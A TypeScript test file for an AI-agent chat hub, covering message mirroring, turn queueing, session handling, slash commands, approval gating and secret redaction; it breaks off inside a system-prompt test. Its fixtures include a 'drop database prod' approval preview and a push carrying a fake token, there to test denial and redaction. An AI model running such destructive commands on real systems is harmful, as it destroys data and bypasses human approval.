import { afterEach, describe, expect, test } from "bun:test";
import type { Database } from "bun:sqlite";
import type * as acp from "@agentclientprotocol/sdk";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { openDatabase, getHubState, setHubState } from "../src/db";
import { appConfigSchema, type AppConfig } from "../src/config";
import {
  AcpError,
  AcpQuotaError,
  AcpTurnError,
  type AcpPermissionRequest,
  type AcpTurnResult,
  type AgentRunner,
  type PromptBlock,
  type SendPromptOptions,
  type StartSessionOptions,
  type StartSessionResult,
} from "../src/acp/runner";
import { appendMessage, createTask, getApprovalRecord } from "../src/kanban/state";
import { type Attachment } from "../src/media";
import {
  HUB_SESSION_RESET_HINT,
  HUB_SESSION_WARN_AGE_SEC,
  HUB_SESSION_WARN_MESSAGES,
  HubOrchestrator,
  LOOP_USAGE,
  SEARCH_CHAT_LIMIT,
  SEARCH_USAGE,
  formatHubSessionLine,
  formatSessionAge,
  isGeoBlockTurnText,
  loopSlug,
  nextLoopId,
  type HubDeps,
  type HubEvent,
} from "../src/hub/orchestrator";
import { buildHubSystemPrompt, MEDIA_PROTOCOL_LINE, renderCronProtocolLine, renderMemoryProtocolLine, renderSearchProtocolLine, systemTimezone } from "../src/hub/prompt";
import { loadFactDocuments, searchHub, type SearchHit, type SearchKind } from "../src/search";
import { renderChatSkillsProtocol } from "../src/skills/render";
import type { MemoryFiles } from "../src/memory";
import { startWsServer, type WsServerHandle } from "../src/channels/ws-server";
import {
  CRON_JOB_ID_PATTERN,
  parseInterval,
  type CronControl,
  type CronJobBuildResult,
  type CronJobInput,
  type CronReloadOutcome,
} from "../src/cron/manager";
import type { CronJobDefinition } from "../src/cron/scheduler";

// ---------------------------------------------------------------------------
// Offline fixtures
// ---------------------------------------------------------------------------

const SECRET = "super-secret-hub-token-9f2";
const HUB_CWD = "/tmp/herald-hub-tests";
const PROJECT_PATH = "/tmp/demo";

function makeConfig(overrides: { skills?: Record<string, unknown> } = {}): AppConfig {
  return appConfigSchema.parse({
    profile: "tests",
    projects: [{ slug: "demo", paths: [PROJECT_PATH] }],
    ...(overrides.skills === undefined ? {} : { skills: overrides.skills }),
  });
}

/** Polls `fn()` until true or the deadline passes. */
async function pollUntil(fn: () => boolean, timeoutMs = 2000, intervalMs = 10): Promise<void> {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    if (fn()) return;
    await new Promise((resolve) => setTimeout(resolve, intervalMs));
  }
  throw new Error("pollUntil: condition not met in time");
}

function sleep(ms: number): Promise<void> {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function deferred(): { promise: Promise<void>; resolve: () => void } {
  let resolve!: () => void;
  const promise = new Promise<void>((r) => {
    resolve = r;
  });
  return { promise, resolve };
}

type MessageFrame = { type: "message"; message: HubEvent extends never ? never : { role: string; source: string; content: string; id: number } };

function messageEvents(events: HubEvent[]): MessageFrame["message"][] {
  return events
    .filter((event): event is Extract<HubEvent, { type: "message" }> => event.type === "message")
    .map((event) => event.message as unknown as MessageFrame["message"]);
}

async function waitForEvent(events: HubEvent[], type: HubEvent["type"], timeoutMs = 2000): Promise<HubEvent> {
  await pollUntil(() => events.some((event) => event.type === type), timeoutMs);
  return events.filter((event) => event.type === type)[0]!;
}

// ---------------------------------------------------------------------------
// Scripted in-memory FakeRunner (offline AgentRunner)
// ---------------------------------------------------------------------------

interface TurnScript {
  text?: string;
  deltas?: string[];
  /** Ordered stream events (supports text_delta and text_reset). */
  events?: Array<{ type: "text_delta"; text: string } | { type: "text_reset"; text: string }>;
  permission?: {
    title: string;
    preview: string;
    kind?: "tool" | "question";
    reason?: string;
    supervisorEligible?: boolean;
    signal?: AbortSignal;
  };
  /** Resolves only when opts.signal aborts, then rejects as cancelled. */
  hang?: boolean;
  throw?: Error;
  /** The turn only settles once this promise resolves (FIFO proofs). */
  wait?: Promise<unknown>;
}

function startResult(sessionId: string, capabilities: Record<string, unknown> = {}): StartSessionResult {
  return {
    sessionId,
    agentCapabilities: capabilities as StartSessionResult["agentCapabilities"],
    loadSessionSupported: true,
    systemPromptAppendSupported: true,
  };
}

function turnResult(sessionId: string, text: string): AcpTurnResult {
  return { sessionId, stopReason: "end_turn", text, cancelled: false };
}

function hangUntilAborted(opts?: SendPromptOptions): Promise<AcpTurnResult> {
  return new Promise((_resolve, reject) => {
    const rejectCancelled = () => reject(new AcpTurnError("Turn cancelled by abort", { cancelled: true }));
    const signal = opts?.signal;
    if (!signal || signal.aborted) {
      rejectCancelled();
      return;
    }
    signal.addEventListener("abort", rejectCancelled, { once: true });
  });
}

class FakeRunner implements AgentRunner {
  readonly startCalls: StartSessionOptions[] = [];
  readonly loadCalls: { sessionId: string; cwd: string; opts?: { systemPromptAppend?: string; mcpServers?: acp.McpServer[] } }[] = [];
  readonly prompts: { sessionId: string; prompt: string | PromptBlock[]; opts?: SendPromptOptions }[] = [];
  readonly decisions: ("allow" | "deny")[] = [];
  readonly cancelCalls: string[] = [];
  readonly closedSessions: string[] = [];
  readonly closeCalls: number[] = [];
  /** agentCapabilities advertised by every startSession/loadSession (spec §3.6). */
  promptCapabilities: Record<string, unknown> = {};
  private callIndex = 0;
  private sessionCount = 0;

  constructor(private readonly scripts: TurnScript[]) {}

  async startSession(opts: StartSessionOptions): Promise<StartSessionResult> {
    this.startCalls.push(opts);
    return startResult(`s_${this.sessionCount++}`, { promptCapabilities: this.promptCapabilities });
  }

  async loadSession(
    sessionId: string,
    cwd: string,
    opts?: { systemPromptAppend?: string; mcpServers?: acp.McpServer[] },
  ): Promise<StartSessionResult> {
    this.loadCalls.push({ sessionId, cwd, opts });
    return startResult(sessionId, { promptCapabilities: this.promptCapabilities });
  }

  async sendPrompt(
    sessionId: string,
    prompt: string | PromptBlock[],
    opts?: SendPromptOptions,
  ): Promise<AcpTurnResult> {
    this.prompts.push({ sessionId, prompt, opts });
    const script: TurnScript = this.scripts[this.callIndex++] ?? {};
    if (script.permission !== undefined) {
      const handler = opts?.onPermissionRequest;
      if (!handler) throw new AcpTurnError("FakeRunner: no permission handler registered");
      const request: AcpPermissionRequest = {
        sessionId,
        requestId: this.callIndex,
        toolCallId: `tool_${this.callIndex}`,
        kind: script.permission.kind ?? "tool",
        title: script.permission.title,
        preview: script.permission.preview,
        options: [{ optionId: "allow_once", name: "Allow once", kind: "allow_once" }],
        reason: script.permission.reason ?? "requires approval",
        ...(script.permission.supervisorEligible !== undefined
          ? { supervisorEligible: script.permission.supervisorEligible }
          : {}),
        signal: script.permission.signal ?? new AbortController().signal,
      };
      this.decisions.push(await handler(request));
    }
    if (script.deltas) {
      for (const delta of script.deltas) {
        opts?.onEvent?.({ type: "text_delta", sessionId, text: delta });
      }
    }
    if (script.events) {
      for (const ev of script.events) {
        if (ev.type === "text_reset") {
          opts?.onEvent?.({ type: "text_reset", sessionId, text: ev.text });
        } else {
          opts?.onEvent?.({ type: "text_delta", sessionId, text: ev.text });
        }
      }
    }
    if (script.wait !== undefined) await script.wait;
    if (script.hang) return hangUntilAborted(opts);
    if (script.throw) throw script.throw;
    return turnResult(sessionId, script.text ?? "ok");
  }

  async cancel(sessionId: string): Promise<void> {
    this.cancelCalls.push(sessionId);
  }

  async closeSession(sessionId: string): Promise<void> {
    this.closedSessions.push(sessionId);
  }

  async close(): Promise<void> {
    this.closeCalls.push(1);
  }
}

// ---------------------------------------------------------------------------
// Harness
// ---------------------------------------------------------------------------

interface Harness {
  db: Database;
  config: AppConfig;
  runner: FakeRunner;
  orch: HubOrchestrator;
  events: HubEvent[];
  factoryCalls: () => number;
}

let activeDb: Database | null = null;
const activeServers: WsServerHandle[] = [];

function makeHarness(
  scripts: TurnScript[],
  overrides: Partial<HubDeps> = {},
  options: { promptCapabilities?: Record<string, unknown> } = {},
): Harness {
  const db = openDatabase(":memory:");
  const config = makeConfig();
  const runner = new FakeRunner(scripts);
  if (options.promptCapabilities !== undefined) runner.promptCapabilities = options.promptCapabilities;
  let factoryCalls = 0;
  const events: HubEvent[] = [];
  const orch = new HubOrchestrator({
    db,
    config,
    secrets: [SECRET],
    runnerFactory: () => {
      factoryCalls += 1;
      return runner;
    },
    cwd: HUB_CWD,
    timeouts: { acpIdleTimeoutMs: 60, approvalTimeoutMs: 200 },
    ...overrides,
  });
  orch.subscribe((event) => events.push(event));
  activeDb = db;
  return { db, config, runner, orch, events, factoryCalls: () => factoryCalls };
}

afterEach(async () => {
  for (const handle of activeServers.splice(0)) {
    await handle.close();
  }
  if (activeDb !== null) {
    await Promise.resolve();
    activeDb.close();
    activeDb = null;
  }
});

function authHeaders(token: string): Record<string, string> {
  return { authorization: `Bearer ${token}` };
}

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

describe("hub orchestrator", () => {
  test("mirrors user messages across surfaces without same-source echo", async () => {
    const h = makeHarness([{ text: "reply one" }, { text: "reply two" }]);
    const cliSeen: HubEvent[] = [];
    const telSeen: HubEvent[] = [];
    h.orch.subscribe((event) => cliSeen.push(event), { source: "cli" });
    h.orch.subscribe((event) => telSeen.push(event), { source: "telegram" });

    const res = await h.orch.handleUserMessage("cli", "  hello there  ");
    expect(res.ok).toBe(true);
    expect(typeof res.messageId).toBe("number");
    await h.orch.idle();

    // Persisted exactly once, trimmed.
    const userRows = h.db.query("SELECT content, source FROM messages WHERE role = 'user'").all() as {
      content: string;
      source: string;
    }[];
    expect(userRows).toEqual([{ content: "hello there", source: "cli" }]);

    // Telegram listener sees the cli user message; cli listener does not.
    const telUser = messageEvents(telSeen).filter((message) => message.role === "user");
    expect(telUser).toHaveLength(1);
    expect(telUser[0]!.source).toBe("cli");
    const cliUser = messageEvents(cliSeen).filter((message) => message.role === "user");
    expect(cliUser).toHaveLength(0);
    // ...but the cli listener still receives the assistant reply.
    const cliAssistant = messageEvents(cliSeen).filter((message) => message.role === "assistant");
    expect(cliAssistant.map((message) => message.content)).toEqual(["reply one"]);

    // Vice versa for telegram.
    await h.orch.handleUserMessage("telegram", "hi from telegram");
    await h.orch.idle();
    const cliUsers = messageEvents(cliSeen).filter((message) => message.role === "user");
    expect(cliUsers).toHaveLength(1);
    expect(cliUsers[0]!.source).toBe("telegram");
    const telUsers = messageEvents(telSeen).filter((message) => message.role === "user");
    expect(telUsers).toHaveLength(1); // still only the cli mirror

    // Assistant replies are persisted with role assistant / source system.
    const assistantRows = h.db.query("SELECT content, source FROM messages WHERE role = 'assistant'").all() as {
      content: string;
      source: string;
    }[];
    expect(assistantRows).toEqual([
      { content: "reply one", source: "system" },
      { content: "reply two", source: "system" },
    ]);
  });

  test("runs queued turns strictly one at a time in FIFO order", async () => {
    const gateOne = deferred();
    const gateTwo = deferred();
    const h = makeHarness([
      { text: "one", wait: gateOne.promise },
      { text: "two", wait: gateTwo.promise },
      { text: "three" },
    ]);

    const r1 = h.orch.handleUserMessage("cli", "one");
    const r2 = h.orch.handleUserMessage("cli", "two");
    const r3 = h.orch.handleUserMessage("cli", "three");
    const [res1, res2, res3] = await Promise.all([r1, r2, r3]);
    expect(res1.queued).toBe(1);
    expect(res2.queued).toBe(2);
    expect(res3.queued).toBe(3);

    await pollUntil(() => h.runner.prompts.length === 1);
    expect(h.runner.prompts[0]!.prompt).toBe("one");
    await sleep(20); // the second turn must not start before the first finishes
    expect(h.runner.prompts.length).toBe(1);

    gateOne.resolve();
    await pollUntil(() => h.runner.prompts.length === 2);
    expect(h.runner.prompts[1]!.prompt).toBe("two");
    gateTwo.resolve();

    await h.orch.idle();
    expect(h.orch.queueLength).toBe(0);
    expect(h.orch.busy).toBe(false);
    expect(h.runner.prompts.map((prompt) => prompt.prompt)).toEqual(["one", "two", "three"]);
  });

  test("creates the ACP runner lazily and reuses the warm session", async () => {
    const h = makeHarness([{ text: "first" }, { text: "second" }], {
      timeouts: { acpIdleTimeoutMs: 5000, approvalTimeoutMs: 200 },
    });

    expect(h.factoryCalls()).toBe(0);
    expect(h.runner.startCalls.length).toBe(0);
    expect(h.orch.activeSessionId).toBeNull();

    await h.orch.handleUserMessage("cli", "first");
    await h.orch.idle();

    expect(h.factoryCalls()).toBe(1);
    expect(h.runner.startCalls.length).toBe(1);
    const start = h.runner.startCalls[0]!;
    expect(start.cwd).toBe(HUB_CWD);
    expect(start.systemPromptAppend).toContain("Profile: tests");
    expect(start.additionalDirectories).toContain(PROJECT_PATH);
    expect(getHubState(h.db, "active_acp_session_id")).toBe("s_0");
    expect(h.orch.activeSessionId).toBe("s_0");

    // Second message reuses the warm handle.
    await h.orch.handleUserMessage("cli", "second");
    await h.orch.idle();
    expect(h.factoryCalls()).toBe(1);
    expect(h.runner.startCalls.length).toBe(1);
    expect(h.runner.loadCalls.length).toBe(0);
    expect(h.runner.prompts[1]!.sessionId).toBe("s_0");
  });

  test("reaps the idle ACP process but keeps the persisted session id", async () => {
    const h = makeHarness([{ text: "warm" }, { text: "after reap" }]);
    await h.orch.handleUserMessage("cli", "warm");
    await h.orch.idle();
    expect(h.runner.closeCalls.length).toBe(0);

    await pollUntil(() => h.events.some((event) => event.type === "session_reaped"), 1000);
    expect(h.runner.closeCalls.length).toBe(1);
    expect(getHubState(h.db, "active_acp_session_id")).toBe("s_0");
    expect(h.orch.activeSessionId).toBe("s_0");

    // Next turn goes through the factory again and loadSession.
    await h.orch.handleUserMessage("cli", "after reap");
    await h.orch.idle();
    expect(h.factoryCalls()).toBe(2);
    expect(h.runner.startCalls.length).toBe(1);
    expect(h.runner.loadCalls).toHaveLength(1);
    const load = h.runner.loadCalls[0]!;
    expect(load.sessionId).toBe("s_0");
    expect(load.cwd).toBe(HUB_CWD);
    expect(load.opts?.systemPromptAppend).toContain("Profile: tests");
    expect(getHubState(h.db, "active_acp_session_id")).toBe("s_0");
  });

  test("a message arriving before the idle timer cancels the reap", async () => {
    // Turn "b" is held open past the FIRST reap timer's original deadline so
    // that "closeCalls === 0" below proves the timer was really cancelled
    // (with a 60 ms timeout, a fast second turn would let the re-armed timer
    // fire inside the sleep window and make the assertion ambiguous).
    const releaseSecond = deferred();
    setTimeout(() => releaseSecond.resolve(), 80);
    const h = makeHarness([{ text: "a" }, { text: "b", wait: releaseSecond.promise }]);
    await h.orch.handleUserMessage("cli", "a");
    await h.orch.idle();
    // Arrives well within the 60 ms idle window.
    await h.orch.handleUserMessage("cli", "b");
    await h.orch.idle();
    // The first timer's deadline (T+60 ms) passed while turn b was held; no close happened.
    expect(h.runner.closeCalls.length).toBe(0);
    // The reap arms again after the second turn and fires normally.
    await pollUntil(() => h.runner.closeCalls.length === 1, 1000);
  });

  test("/new closes the session and starts fresh on the next turn", async () => {
    const h = makeHarness([{ text: "warm" }, { text: "fresh" }], {
      timeouts: { acpIdleTimeoutMs: 5000, approvalTimeoutMs: 200 },
    });
    await h.orch.handleUserMessage("cli", "warm");
    await h.orch.idle();
    expect(getHubState(h.db, "active_acp_session_id")).toBe("s_0");

    const res = await h.orch.handleCommand("cli", "/new");
    expect(res.ok).toBe(true);
    expect(res.command).toBe("new");
    expect(h.runner.closedSessions).toContain("s_0");
    expect(h.runner.closeCalls.length).toBe(1);
    expect(getHubState(h.db, "active_acp_session_id")).toBeNull();
    expect(h.orch.activeSessionId).toBeNull();
    expect(h.events.some((event) => event.type === "session_reset")).toBe(true);

    await h.orch.handleUserMessage("cli", "fresh");
    await h.orch.idle();
    expect(h.runner.startCalls.length).toBe(2);
    expect(getHubState(h.db, "active_acp_session_id")).toBe("s_1");
  });

  test("/new with no session is a no-op that still succeeds", async () => {
    const h = makeHarness([]);
    const res = await h.orch.handleCommand("cli", "/new");
    expect(res.ok).toBe(true);
    expect(res.command).toBe("new");
    expect(res.droppedQueued).toBe(0);
    expect(h.factoryCalls()).toBe(0);
  });

  test("/stop cancels the in-flight turn and drops queued messages", async () => {
    const h = makeHarness([{ hang: true }, { hang: true }]);
    await h.orch.handleUserMessage("cli", "long task");
    await pollUntil(() => h.runner.prompts.length === 1);

    const res = await h.orch.handleCommand("cli", "/stop");
    expect(res.ok).toBe(true);
    expect(res.command).toBe("stop");
    expect(res.droppedQueued).toBe(0);
    expect(h.runner.cancelCalls).toContain("s_0");

    await h.orch.idle();
    const completed = h.events.filter(
      (event): event is Extract<HubEvent, { type: "turn_completed" }> => event.type === "turn_completed",
    );
    expect(completed.some((event) => event.cancelled)).toBe(true);
    const notice = messageEvents(h.events).find((message) => message.content.includes("Stopped (dropped"));
    expect(notice).toBeDefined();

    // /stop while idle
    const idleRes = await h.orch.handleCommand("cli", "/stop");
    expect(idleRes).toEqual({ ok: false, reason: "idle" });

    // Queued messages are dropped on /stop.
    await h.orch.handleUserMessage("cli", "second long");
    await pollUntil(() => h.runner.prompts.length === 2);
    const q1 = h.orch.handleUserMessage("cli", "q1");
    const q2 = h.orch.handleUserMessage("cli", "q2");
    await Promise.all([q1, q2]);
    const res2 = await h.orch.handleCommand("cli", "/stop");
    expect(res2.droppedQueued).toBe(2);
    await h.orch.idle();
    const stopped = h.events.filter(
      (event): event is Extract<HubEvent, { type: "stopped" }> => event.type === "stopped",
    );
    expect(stopped.some((event) => event.droppedQueued === 2)).toBe(true);
    expect(h.runner.prompts.some((prompt) => prompt.prompt === "q1")).toBe(false);
    expect(h.runner.prompts.some((prompt) => prompt.prompt === "q2")).toBe(false);
  });

  test("first approval resolution wins and the second reports already_resolved", async () => {
    const h = makeHarness([
      {
        permission: { title: "Run git push", preview: `git push origin main token=${SECRET}` },
        text: "pushed",
      },
    ]);
    await h.orch.handleUserMessage("cli", "please push");
    const event = await waitForEvent(h.events, "approval_needed");
    if (event.type !== "approval_needed") throw new Error("expected approval_needed");
    const approvalId = event.approval.approvalId;
    expect(event.approval.preview).toContain("[REDACTED]");
    expect(event.approval.preview).not.toContain(SECRET);

    const row = h.db.query("SELECT status, task_id FROM approvals WHERE id = ?").get(approvalId) as {
      status: string;
      task_id: string | null;
    };
    expect(row.status).toBe("pending");
    expect(row.task_id).toBeNull();

    const first = h.orch.resolveApproval(approvalId, true, "telegram");
    const second = h.orch.resolveApproval(approvalId, false, "cli");
    expect(first).toEqual({ ok: true, scope: "once", suggestedRule: null, taskId: null });
    expect(second).toEqual({ ok: false, reason: "already_resolved" });

    await h.orch.idle();
    // The waiter's promise settles on a microtask after the synchronous resolve().
    expect(h.runner.decisions).toEqual(["allow"]);

    const record = getApprovalRecord(h.db, approvalId);
    expect(record?.status).toBe("approved");
    expect(record?.resolvedBy).toBe("telegram");
  });

  test("approval timeout denies and persists status timeout", async () => {
    const h = makeHarness([
      { permission: { title: "Delete prod", preview: "drop database prod" }, text: "never" },
    ]);
    await h.orch.handleUserMessage("cli", "go");
    await waitForEvent(h.events, "approval_needed");
    await h.orch.idle(); // resolves once the 200 ms approval timeout fired
    expect(h.runner.decisions).toEqual(["deny"]);
    const record = getApprovalRecord(h.db, h.runner.prompts[0] ? undefined as never as string : "");
    // find the row via SQL instead (id unknown here)
    const rows = h.db.query("SELECT id, status, resolved_by FROM approvals WHERE status = 'timeout'").all() as {
      id: string;
      status: string;
      resolved_by: string | null;
    }[];
    expect(rows).toHaveLength(1);
    expect(rows[0]!.resolved_by).toBe("timeout");
    void record;
  });

  test("quota, auth and generic errors keep the queue alive with redacted messages", async () => {
    const h = makeHarness([
      { throw: new AcpQuotaError("RESOURCE_EXHAUSTED (code 429)") },
      { throw: new Error(`boom token=${SECRET}`) },
      { throw: new AcpError("Antigravity authentication required", { code: -32000 }) },
      { text: "finally ok" },
    ]);
    const results = await Promise.all([
      h.orch.handleUserMessage("cli", "m1"),
      h.orch.handleUserMessage("cli", "m2"),
      h.orch.handleUserMessage("cli", "m3"),
      h.orch.handleUserMessage("cli", "m4"),
    ]);
    expect(results.every((result) => result.ok)).toBe(true);
    await h.orch.idle();

    const errors = h.events.filter(
      (event): event is Extract<HubEvent, { type: "turn_error" }> => event.type === "turn_error",
    );
    expect(errors).toHaveLength(3);
    expect(errors[0]!.isQuotaError).toBe(true);
    expect(errors[1]!.isQuotaError).toBe(false);
    expect(errors[1]!.message).toContain("[REDACTED]");
    expect(errors[1]!.message).not.toContain(SECRET);

    const notices = messageEvents(h.events)
      .filter((message) => message.role === "system")
      .map((message) => message.content);
    expect(notices.some((content) => /quota/i.test(content))).toBe(true);
    expect(notices.some((content) => content.includes("agy login"))).toBe(true);
    expect(notices.some((content) => content.includes("[REDACTED]"))).toBe(true);
    expect(notices.some((content) => content.includes(SECRET))).toBe(false);

    // The queue survived: the fourth turn ran and persisted its reply.
    expect(h.runner.prompts).toHaveLength(4);
    const lastAssistant = h.db
      .query("SELECT content FROM messages WHERE role = 'assistant' AND content = 'finally ok'")
      .all();
    expect(lastAssistant).toHaveLength(1);
  });

  test("quota reported through normal turn text is treated as a quota failure", async () => {
    const h = makeHarness([{ text: "RESOURCE_EXHAUSTED (code 429)" }, { text: "second ok" }]);
    const r1 = h.orch.handleUserMessage("cli", "m1");
    const r2 = h.orch.handleUserMessage("cli", "m2");
    await Promise.all([r1, r2]);
    await h.orch.idle();
    const errors = h.events.filter(
      (event): event is Extract<HubEvent, { type: "turn_error" }> => event.type === "turn_error",
    );
    expect(errors).toHaveLength(1);
    expect(errors[0]!.isQuotaError).toBe(true);
    // The quota text itself is not persisted as an assistant reply.
    const persisted = h.db
      .query("SELECT content FROM messages WHERE content LIKE '%RESOURCE_EXHAUSTED%'")
      .all();
    expect(persisted).toHaveLength(0);
    expect(h.runner.prompts).toHaveLength(2);
  });

  test("turn events stream redacted deltas and completion", async () => {
    const h = makeHarness([{ deltas: [`hello token=${SECRET}`, " world"], text: `hello token=${SECRET} world` }]);
    const turnStarted = new Promise<void>((resolve) => {
      h.orch.subscribe((event) => {
        if (event.type === "turn_started") resolve();
      });
    });
    await h.orch.handleUserMessage("cli", "stream");
    await turnStarted;
    await h.orch.idle();

    const deltas = h.events.filter(
      (event): event is Extract<HubEvent, { type: "turn_text_delta" }> => event.type === "turn_text_delta",
    );
    expect(deltas.length).toBeGreaterThan(0);
    expect(deltas.every((event) => !event.text.includes(SECRET))).toBe(true);
    const completed = h.events.find(
      (event): event is Extract<HubEvent, { type: "turn_completed" }> => event.type === "turn_completed",
    );
    expect(completed?.text).toContain("[REDACTED]");
    expect(completed?.cancelled).toBe(false);
    expect(completed?.stopReason).toBe("end_turn");
    // Result text wins over accumulated deltas.
    const assistant = h.db
      .query("SELECT content FROM messages WHERE role = 'assistant'")
      .get() as { content: string };
    expect(assistant.content).toContain("world");
  });

  test("mid-turn text_reset clears stale deltas, redacts reset text, and persists only retried output", async () => {
    const h = makeHarness([
      {
        events: [
          { type: "text_delta", text: "1. **`t_partial" },
          { type: "text_reset", text: "" },
          { type: "text_delta", text: "Confirmed! Clean retried answer." },
        ],
        // Empty result.text forces finishTurn to fall back to deltas.join("").
        text: "",
      },
      {
        events: [
          { type: "text_delta", text: "stale prefix" },
          { type: "text_reset", text: `kept token=${SECRET}\n` },
          { type: "text_delta", text: "retried tail" },
        ],
        text: "",
      },
    ]);
    await h.orch.handleUserMessage("cli", "first");
    await h.orch.handleUserMessage("cli", "second");
    await h.orch.idle();

    const resets = h.events.filter(
      (event): event is Extract<HubEvent, { type: "turn_text_reset" }> => event.type === "turn_text_reset",
    );
    expect(resets).toHaveLength(2);
    expect(resets[0]!.text).toBe("");
    expect(resets[1]!.text).toContain("[REDACTED]");
    expect(resets[1]!.text).not.toContain(SECRET);

    const rows = h.db
      .query("SELECT content FROM messages WHERE role = 'assistant' ORDER BY id ASC")
      .all() as Array<{ content: string }>;
    expect(rows.map((r) => r.content)).toEqual([
      "Confirmed! Clean retried answer.",
      "kept token=[REDACTED]\nretried tail",
    ]);
  });

  test("cancelled turn after mid-turn text_reset reports only post-reset deltas", async () => {
    const h = makeHarness([
      {
        events: [
          { type: "text_delta", text: "aborted partial **`" },
          { type: "text_reset", text: "" },
          { type: "text_delta", text: "restarted cleanly" },
        ],
        hang: true,
      },
    ]);
    await h.orch.handleUserMessage("cli", "cancel me");
    await waitForEvent(h.events, "turn_text_reset");
    await pollUntil(() =>
      h.events.some((e) => e.type === "turn_text_delta" && e.text === "restarted cleanly"),
    );
    await h.orch.handleCommand("cli", "/stop");
    await h.orch.idle();

    const completed = h.events.find(
      (event): event is Extract<HubEvent, { type: "turn_completed" }> => event.type === "turn_completed",
    );
    expect(completed?.cancelled).toBe(true);
    expect(completed?.text).toBe("restarted cleanly");
    expect(completed?.text).not.toContain("aborted partial");
  });

  test("resolveApproval: unknown id is not_found, dispatcher stub is consulted", async () => {
    const withoutDispatcher = makeHarness([]);
    expect(withoutDispatcher.orch.resolveApproval("a_nope", true, "cli")).toEqual({
      ok: false,
      reason: "not_found",
    });

    const delegated: { id: string; allow: boolean; source?: string }[] = [];
    const h = makeHarness([], {
      dispatcher: {
        resolveApproval: (id, allow, source) => {
          delegated.push({ id, allow, source });
          return { ok: true };
        },
      },
    });
    const res = h.orch.resolveApproval("a_kanban", true, "telegram");
    expect(res).toEqual({ ok: true });
    expect(delegated).toEqual([{ id: "a_kanban", allow: true, source: "telegram" }]);
  });

  test("/usage, /tasks and unknown commands", async () => {
    const h = makeHarness([], {
      runUsage: async () => `plan: 42% used token=${SECRET}`,
    });

    const usage = await h.orch.handleCommand("cli", "/usage");
    expect(usage.ok).toBe(true);
    expect(usage.command).toBe("usage");
    expect(usage.text).toContain("[REDACTED]");
    expect(usage.text).not.toContain(SECRET);
    expect(h.events.some((event) => event.type === "usage" && event.text === usage.text)).toBe(true);

    const ready = createTask(h.db, { title: "Fix the bug", projectSlug: "demo", workflow: "single-pass" });
    const done = createTask(h.db, { title: "Done thing", projectSlug: "demo", workflow: "single-pass" });
    h.db.run("UPDATE tasks SET status = 'done' WHERE id = ?", [done.id]);
    const tasks = await h.orch.handleCommand("cli", "/TASKS");
    expect(tasks.ok).toBe(true);
    expect(tasks.command).toBe("tasks");
    expect(tasks.text).toContain(`${ready.id} [ready] Fix the bug`);
    expect(tasks.text).not.toContain("Done thing");

    const unknown = await h.orch.handleCommand("cli", "/frobnicate now");
    expect(unknown).toEqual({ ok: false, reason: "unknown_command" });
    // The hint lists every implemented command, so it can never go stale.
    expect(
      messageEvents(h.events).some((message) => message.content === "Unknown command: frobnicate. Known: /new, /stop, /usage, /status, /tasks, /skills, /loop, /search, /model, /intake, /sleep, /task, /wave, /update, /retro, /doctor"),
    ).toBe(true);

    // Active skills invoked as /<name> resolve via resolveSlashSkill, keep chat clean,
    // send full SKILL.md instructions to the runner, record telemetry, and suggest closest match on typos.
    const usedSkillIds: string[] = [];
    const seenPrompts: Array<string | unknown[]> = [];
    const hSkills = makeHarness([], {
      resolveSlashSkill: (name) =>
        name.toLowerCase() === "morning-letter"
          ? {
              id: "profile/morning-letter",
              name: "morning-letter",
              description: "Use when writing morning plan",
              skillMd: "/tmp/skills/morning-letter/SKILL.md",
              body: "Draft the morning plan from Jira and OKRs.",
            }
          : null,
      listSlashSkills: () => [
        { name: "morning-letter", description: "Use when writing morning plan", scope: "profile" },
      ],
      onSkillUsed: (id) => usedSkillIds.push(id),
      runnerFactory: () => {
        const inner = new FakeRunner([{ text: "Morning plan ready" }]);
        const origSend = inner.sendPrompt.bind(inner);
        inner.sendPrompt = async (sessionId, prompt, opts) => {
          seenPrompts.push(prompt);
          return origSend(sessionId, prompt, opts);
        };
        return inner;
      },
    });
    const skillRun = await hSkills.orch.handleUserMessage("cli", "/morning-letter today");
    expect(skillRun.ok).toBe(true);
    await hSkills.orch.idle();
    expect(usedSkillIds).toEqual(["profile/morning-letter"]);
    expect(seenPrompts.length).toBe(1);
    expect(String(seenPrompts[0])).toContain("Draft the morning plan from Jira and OKRs.");
    expect(String(seenPrompts[0])).toContain("User arguments: today");
    expect(
      messageEvents(hSkills.events).some((m) => m.role === "user" && m.content === "/morning-letter today"),
    ).toBe(true);

    const typo = await hSkills.orch.handleUserMessage("cli", "/morning-let");
    expect(typo).toEqual({ ok: false, reason: "unknown_command" });
    expect(
      messageEvents(hSkills.events).some((m) => m.content.includes("Did you mean /morning-letter?")),
    ).toBe(true);

    // runUsage failures become a redacted system message, never a throw.
    const h2 = makeHarness([], {
      runUsage: async () => {
        throw new Error(`usage blew up token=${SECRET}`);
      },
    });
    const failing = await h2.orch.handleCommand("telegram", "/usage");
    expect(failing.ok).toBe(true);
    expect(failing.text).toContain("[REDACTED]");
    expect(failing.text).not.toContain(SECRET);

    // Concurrent /usage calls coalesce into one runUsage invocation and one system message.
    let calls = 0;
    let releaseUsage!: (val: string) => void;
    const h3 = makeHarness([], {
      runUsage: async () => {
        calls += 1;
        return new Promise<string>((resolve) => {
          releaseUsage = resolve;
        });
      },
    });
    const p1 = h3.orch.handleCommand("cli", "/usage");
    const p2 = h3.orch.handleCommand("cli", "/usage");
    releaseUsage("Gemini Models\tFive Hour Limit Remaining\t60%");
    const [r1, r2] = await Promise.all([p1, p2]);
    expect(calls).toBe(1);
    expect(r1).toEqual(r2);
    expect(messageEvents(h3.events).length).toBe(1);
  });

  test("buildHubSystemPrompt renders profile, projects, CLI and rules deterministically", () => {
    const config = makeConfig();
    const prompt = buildHubSystemPrompt(config, "/usr/local/bin/herald", {
      workflowTexts: [{ name: "PR Flow", content: "Ship it in small PRs." }],
    });
    expect(prompt).toContain("Profile: tests");
    expect(prompt).toContain("Execution mode: gated");
    expect(prompt).toContain("Hub model: agent default");
    expect(prompt).toContain(`- demo (demo) branch=main paths=${PROJECT_PATH}`);
    expect(prompt).toContain('/usr/local/bin/herald task create --project <slug> --title "..."');
    expect(prompt).toContain("--project general");
    expect(prompt).toContain('/usr/local/bin/herald task complete <task-id> --summary "..."');
    // The approval id (not the task id) is what `task approve` takes; the
    // prompt must spell that out so the agent never passes a task id.
